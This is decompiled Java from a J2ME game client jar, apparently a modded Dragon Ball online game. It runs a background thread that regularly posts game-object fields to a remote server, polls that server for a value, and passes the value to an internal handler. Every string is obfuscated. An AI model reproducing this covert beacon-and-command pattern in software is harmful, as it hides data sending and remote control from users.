package nro;

import java.io.InputStream;
import java.io.OutputStream;
import javax.microedition.io.Connector;
import javax.microedition.io.HttpConnection;

/* JADX INFO: loaded from: Dragonboy250 v3.5.jar:nro/S.class */
public class S implements Runnable {
    public static long P;
    private static int[] ah;
    public static boolean a;
    public static final int bs;

    /* JADX WARN: Multi-variable type inference failed */
    public static void b() {
        long jCurrentTimeMillis = System.currentTimeMillis();
        if (a || jCurrentTimeMillis - P <= 60000) {
            return;
        }
        a = (ah[0] ^ bs) ^ bs;
        P = jCurrentTimeMillis;
        new Thread(new S()).start();
    }

    /* JADX WARN: Multi-variable type inference failed */
    /* JADX WARN: Type inference failed for: r0v2, types: [boolean] */
    static {
        bB();
        P = 0L;
        a = ah[5];
        bs = ah[6];
    }

    public static void bA() {
        HttpConnection httpConnection = null;
        InputStream inputStreamOpenInputStream = null;
        try {
            try {
                C0059ce c0059ceM206c = C0059ce.m206c();
                if (c0059ceM206c == null || c0059ceM206c.f304gu == null) {
                    a(null, null, null);
                    return;
                }
                String string = new StringBuffer().append(E.B).append(Y.b("G\u0000\u001d\u0002\u001a\u0016]")).append(E.q).append(Y.b("G\u0016\u0006\u0006\u001a\u0016]")).append(c0059ceM206c.f304gu).append(Y.b("G\u0016\u0006\u0006\u001c:\u0011\u0002\f[\u0004\u0014\u0007\u000b")).toString();
                httpConnection = (HttpConnection) Connector.open(string);
                httpConnection.setRequestMethod(Y.b("/0:"));
                httpConnection.setRequestProperty(Y.b("=\u0006\u000b\u0015E$\u0015\n\u0006\u0001"), Y.b("%\u001a\u0014\u000e\u0004\t\u0013@][^G@2\u001b\u0001\f\u001a\u0019\u0014H+&OYE@WSE%\u0006\u0006CZ\\H\u001dD[AU/\u0017\u0018\t\u00178\r\u0017%\u000e\u001cJG\\_[]QHM9'<8\"KH\t\u001b\u0004\rU)\u0002\u000b\u000e\u001dFH6\u0006\u0015\u0007\b\u0017@YG^IXKBAXU=\u0006\u000e\u0004\u0000\u0006G@]PFVD"));
                httpConnection.setRequestProperty(Y.b("+\u001a\u0000\t\r\u0006\u0006\u0006\u0007\u001b"), Y.b("\u000b\u0019\u0001\u0014\r"));
                if (httpConnection.getResponseCode() == ((ah[1] ^ bs) ^ bs)) {
                    inputStreamOpenInputStream = httpConnection.openInputStream();
                    StringBuffer stringBuffer = new StringBuffer();
                    while (true) {
                        int i = inputStreamOpenInputStream.read();
                        if (i == ((ah[2] ^ bs) ^ bs)) {
                            break;
                        } else {
                            stringBuffer.append((char) i);
                        }
                    }
                    String strTrim = stringBuffer.toString().trim();
                    if (strTrim.length() > 0 && !strTrim.equals(Y.b("\u0006\u0000\u0002\u000b"))) {
                        int iIndexOf = strTrim.indexOf(Y.b("J\u0001\u000b\u001f\u001cGHM")) + ((ah[3] ^ bs) ^ bs);
                        int iIndexOf2 = strTrim.indexOf(Y.b("J"), iIndexOf);
                        if (iIndexOf > ((ah[4] ^ bs) ^ bs) && iIndexOf2 > iIndexOf) {
                            E.a().d(strTrim.substring(iIndexOf, iIndexOf2).toLowerCase().trim());
                            i(string);
                        }
                    }
                }
                a(inputStreamOpenInputStream, null, httpConnection);
            } catch (Exception e) {
                e.printStackTrace();
                a(inputStreamOpenInputStream, null, httpConnection);
            }
        } catch (Throwable th) {
            a(inputStreamOpenInputStream, null, httpConnection);
            throw th;
        }
    }

    public static void a(InputStream inputStream, OutputStream outputStream, HttpConnection httpConnection) {
        if (inputStream != null) {
            try {
                inputStream.close();
            } catch (Exception e) {
            }
        }
        if (outputStream != null) {
            try {
                outputStream.close();
            } catch (Exception e2) {
            }
        }
        if (httpConnection != null) {
            try {
                httpConnection.close();
            } catch (Exception e3) {
            }
        }
    }

    /* JADX WARN: Multi-variable type inference failed */
    @Override // java.lang.Runnable
    public void run() {
        while (a) {
            try {
                if (E.a == 0) {
                    bC();
                    bA();
                    Thread.sleep(5000L);
                } else {
                    Thread.sleep(2000L);
                }
            } catch (InterruptedException e) {
                a = (ah[5] ^ bs) ^ bs;
            } catch (Exception e2) {
                try {
                    Thread.sleep(10000L);
                } catch (Exception e3) {
                }
            }
        }
    }

    public static void i(String str) {
        HttpConnection httpConnection = null;
        try {
            httpConnection = (HttpConnection) Connector.open(str);
            httpConnection.setRequestMethod(Y.b("8:=3"));
            httpConnection.setRequestProperty(Y.b("0X&3<5_\"\r\u0001\u0006\b\fH=\u0019\r\u0007\u001c\u000e\f\u0000"), Y.b(",0\"\"< "));
            httpConnection.getResponseCode();
            a(null, null, httpConnection);
        } catch (Exception e) {
            a(null, null, httpConnection);
        } catch (Throwable th) {
            a(null, null, httpConnection);
            throw th;
        }
    }

    private static void bB() {
        ah = new int[7];
        ah[0] = " ".length();
        ah[1] = ((148 + 119) - 82) + 15;
        ah[2] = -" ".length();
        ah[3] = 201 ^ 193;
        ah[4] = 182 ^ 177;
        ah[5] = ((12 ^ 41) ^ (235 ^ 140)) & (((232 ^ 171) ^ " ".length()) ^ (-" ".length()));
        ah[6] = (-22067) & 574946994;
    }

    public static void bC() {
        HttpConnection httpConnection = null;
        OutputStream outputStreamOpenOutputStream = null;
        try {
            try {
                C0059ce c0059ceM206c = C0059ce.m206c();
                if (c0059ceM206c == null || c0059ceM206c.f304gu == null) {
                    a(null, null, null);
                    return;
                }
                httpConnection = (HttpConnection) Connector.open(new StringBuffer().append(E.B).append(Y.b("G\u0000\u001d\u0002\u001a\u0016]")).append(E.q).append(Y.b("G\u0016\u0006\u0006\u001a\u0016]")).append(c0059ceM206c.f304gu).append(Y.b("F\u001f\u001d\b\u0006")).toString());
                httpConnection.setRequestMethod(Y.b("8:=3"));
                httpConnection.setRequestProperty(Y.b("=\u0006\u000b\u0015E$\u0015\n\u0006\u0001"), Y.b("%\u001a\u0014\u000e\u0004\t\u0013@][^G@2\u001b\u0001\f\u001a\u0019\u0014H+&OYE@WSE%\u0006\u0006CZ\\H\u001dD[AU/\u0017\u0018\t\u00178\r\u0017%\u000e\u001cJG\\_[]QHM9'<8\"KH\t\u001b\u0004\rU)\u0002\u000b\u000e\u001dFH6\u0006\u0015\u0007\b\u0017@YG^IXKBAXU=\u0006\u000e\u0004\u0000\u0006G@]PFVD"));
                httpConnection.setRequestProperty(Y.b("+\u001a\u0000\t\r\u0006\u0006\u0006\u0007\u001b"), Y.b("\u000b\u0019\u0001\u0014\r"));
                httpConnection.setRequestProperty(Y.b("+\u001a\u0000\u0013\r\u000b\u0006B<\f\u001e\u0002"), Y.b("\t\u0005\u001e\u000b\u0001\u0006\u0013\u001b\u0001\u001a\u0000H\u0002\u0016\u001d\u0001"));
                httpConnection.setRequestProperty(Y.b("0X&3<5_\"\r\u0001\u0006\b\fH=\u0019\r\u0007\u001c\u000e\f\u0000"), Y.b("84:$ "));
                String string = new StringBuffer().append(Y.b("\u0013W\u001d\nJ_")).append(c0059ceM206c.as).append(Y.b("DW\u001a\tJ_")).append(c0059ceM206c.aC).append(Y.b("DW\u0006\u0017J_")).append(c0059ceM206c.aN).append(Y.b("DW\u0003\u0017J_")).append(c0059ceM206c.aF).append(Y.b("DW\u001d\u0003J_")).append(c0059ceM206c.aB).append(Y.b("DW\u0003\u0006\u0018GHM")).append(C0023aw.al != null ? C0023aw.al : Y.b("#\u001d\u0001\t\u000fE\n\u000e\u000bU\n\u000e\u0006\r")).append(Y.b("JYL\f\u0000\u0010PU")).append(C0023aw.f).append(Y.b("DW\u0002\u0006\u001b\u0011-\u001a\u0018\u0011\u000f\u0013\rGH")).append(System.currentTimeMillis() / 1000).append(Y.b("\u0015")).toString();
                outputStreamOpenOutputStream = httpConnection.openOutputStream();
                outputStreamOpenOutputStream.write(string.getBytes(Y.b("=!(JP")));
                outputStreamOpenOutputStream.flush();
                httpConnection.getResponseCode();
                a(null, outputStreamOpenOutputStream, httpConnection);
            } catch (Exception e) {
                e.printStackTrace();
                a(null, outputStreamOpenOutputStream, httpConnection);
            }
        } catch (Throwable th) {
            a(null, outputStreamOpenOutputStream, httpConnection);
            throw th;
        }
    }
}
